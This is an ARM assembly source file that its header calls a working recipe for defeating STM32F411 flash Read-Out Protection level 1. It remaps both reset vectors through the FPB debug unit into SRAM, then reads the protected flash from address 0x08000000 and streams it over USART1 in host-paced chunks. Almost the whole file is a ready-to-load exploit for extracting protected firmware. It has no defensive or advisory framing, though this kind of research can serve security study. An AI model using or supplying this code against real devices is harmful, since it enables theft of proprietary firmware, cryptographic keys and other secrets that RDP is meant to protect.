/*
 * STM32F4 (F411) — RDP1 FLASH DUMPER (COMP0+COMP1 reset-vector remap)
 *
 * The working RDP1 recipe (see RDP1_FPB_INVESTIGATION.md):
 *   FPB remaps BOTH reset vectors into SRAM so the vector fetch touches ZERO flash:
 *     FP_COMP0=0x05 (addr 0x04 -> PC = stage2)   slot 0x20000020
 *     FP_COMP1=0x01 (addr 0x00 -> SP = 0x20005000) slot 0x20000024
 *   Remapping only PC (COMP0) faults the SP flash-read at RDP1 and stage2 never runs.
 * Stage 2 is entered as a FLASH-origin boot, so a DIRECT ldr from 0x08000000 is
 * permitted under RDP1 -> stream it over USART1.
 *
 * Protocol (flow-controlled full dump):
 *   "RDP1" + CPUID(4 LE), then the host paces the dump: each ACK byte it sends
 *   releases ONE 16-byte chunk (4 LE words) from an incrementing flash address,
 *   starting at 0x08000000. We block on RX between chunks, so the host never
 *   overruns and a one-shot header can't be raced past. The host stops ACKing
 *   when it has enough; we then block harmlessly until the next launch.
 * USART1 PA9 TX + PA10 RX (AF7), 115200 8N1 @16MHz HSI. Load 0x20000000, SP 0x20005000.
 */
.syntax unified
.thumb
.cpu cortex-m4

.section .text

.word 0x20005000
.word nop_sled + 1

nop_sled:
.rept 252
    nop
.endr

/* ===== STAGE 1: FPB COMP0(PC)+COMP1(SP) remap + LED solid ===== */
stage1_start:
    ldr r0, =0xB1B1B1B1
    ldr r1, =0x2000FF00
    str r0, [r1]
    ldr r0, =stage2_start + 1     /* PC(0x04) -> slot 0x20000020 */
    ldr r1, =0x20000020
    str r0, [r1]
    ldr r0, =0x20005000           /* SP(0x00) -> slot 0x20000024 */
    ldr r1, =0x20000024
    str r0, [r1]
    ldr r0, =0xE0002000
    movs r1, #3                   /* FP_CTRL EN+KEY */
    str r1, [r0, #0]
    movs r1, #0x20                /* FP_REMAP base 0x20000020 */
    str r1, [r0, #4]
    movs r1, #0x05                /* FP_COMP0 EN + addr 0x04 (PC) */
    str r1, [r0, #8]
    movs r1, #0x01                /* FP_COMP1 EN + addr 0x00 (SP) */
    str r1, [r0, #0x0C]
    bl usart_init
    ldr r5, =0x40020818
    ldr r1, =(1 << 29)           /* LED solid */
    str r1, [r5]
s1_loop:
    movs r0, #0x53               /* 'S' */
    bl uart_send_byte
    movs r0, #0x31               /* '1' */
    bl uart_send_byte
    ldr r2, =120000
1:  subs r2, #1
    bne 1b
    b s1_loop

/* ===== STAGE 2: header + CPUID + flow-controlled full-flash dump ===== */
.align 2
stage2_start:
    ldr sp, =0x20005000
    cpsid i
    ldr r0, =0xE000ED08
    ldr r1, =0x20000000
    str r1, [r0]                 /* VTOR -> SRAM */
    ldr r0, =0xB2B2B2B2
    ldr r1, =0x2000FF04
    str r0, [r1]
    bl usart_init                /* r4 = USART1 base (TX + RX) */
    /* header "RDP1" + CPUID, sent ONCE; then we block for the host's first ACK.
       The host has unlimited time to scan the header + read CPUID before ACKing,
       so a one-shot can't be missed and nothing overruns. */
    movs r0, #0x52
    bl uart_send_byte
    movs r0, #0x44
    bl uart_send_byte
    movs r0, #0x50
    bl uart_send_byte
    movs r0, #0x31
    bl uart_send_byte
    ldr r6, =0xE000ED00          /* CPUID @ 0xE000ED00 */
    ldr r3, [r6]
    bl send_word
    /* Flow-controlled dump: each host ACK byte releases one 16-byte chunk
       (4 LE words) from an incrementing flash address. Direct ldr (flash-origin
       boot => RDP1 permits it on this family). */
    ldr r5, =0x08000000
dump_chunk:
    bl uart_recv_byte            /* wait for host ACK */
    ldr r3, [r5]
    bl send_word
    adds r5, r5, #4
    ldr r3, [r5]
    bl send_word
    adds r5, r5, #4
    ldr r3, [r5]
    bl send_word
    adds r5, r5, #4
    ldr r3, [r5]
    bl send_word
    adds r5, r5, #4
    b dump_chunk

/* send r3 as 4 bytes LE; clobbers r0-r1 (r3 preserved by caller need not) */
send_word:
    push {r3, lr}
    mov r0, r3
    bl uart_send_byte
    ldr r3, [sp]
    lsrs r0, r3, #8
    bl uart_send_byte
    ldr r3, [sp]
    lsrs r0, r3, #16
    bl uart_send_byte
    ldr r3, [sp]
    lsrs r0, r3, #24
    bl uart_send_byte
    pop {r3, pc}

/* ===== USART1 init: PA9 AF7 TX + PC13 out; r4 = USART1 base ===== */
usart_init:
    ldr r0, =0x40023830
    ldr r1, [r0]
    orr r1, r1, #0x1
    orr r1, r1, #0x4
    str r1, [r0]
    ldr r0, =0x40023844
    ldr r1, [r0]
    orr r1, r1, #0x10
    str r1, [r0]
    movs r3, #2000
4:  subs r3, #1
    bne 4b
    ldr r0, =0x40020000          /* GPIOA MODER: PA9 TX + PA10 RX = AF */
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 18)
    orr r1, r1, #(0x2 << 18)
    bic r1, r1, #(0x3 << 20)
    orr r1, r1, #(0x2 << 20)
    str r1, [r0]
    ldr r0, =0x40020024          /* GPIOA AFRH: PA9 + PA10 = AF7 (USART1) */
    ldr r1, [r0]
    bic r1, r1, #(0xF << 4)
    orr r1, r1, #(0x7 << 4)
    bic r1, r1, #(0xF << 8)
    orr r1, r1, #(0x7 << 8)
    str r1, [r0]
    ldr r0, =0x40020800
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 26)
    orr r1, r1, #(0x1 << 26)
    str r1, [r0]
    ldr r0, =0x40011008
    movs r1, #0x8B
    str r1, [r0]
    ldr r0, =0x4001100C          /* CR1 = UE | TE | RE */
    movw r1, #0x200C
    str r1, [r0]
    ldr r4, =0x40011000
    bx lr

/* r4 = USART1 base; clobbers r0-r2 */
uart_send_byte:
    and r0, r0, #0xFF
    ldr r2, =200000
5:  ldr r1, [r4]
    tst r1, #0x80
    bne 6f
    subs r2, #1
    bne 5b
6:  str r0, [r4, #4]
    bx lr

/* wait for RXNE (SR bit5), return byte in r0; blocks until the host sends.
   clobbers r1. This is the flow-control gate — one ACK per 16-byte chunk. */
uart_recv_byte:
8:  ldr r1, [r4]
    tst r1, #0x20
    beq 8b
    ldr r0, [r4, #4]
    and r0, r0, #0xFF
    bx lr

.pool
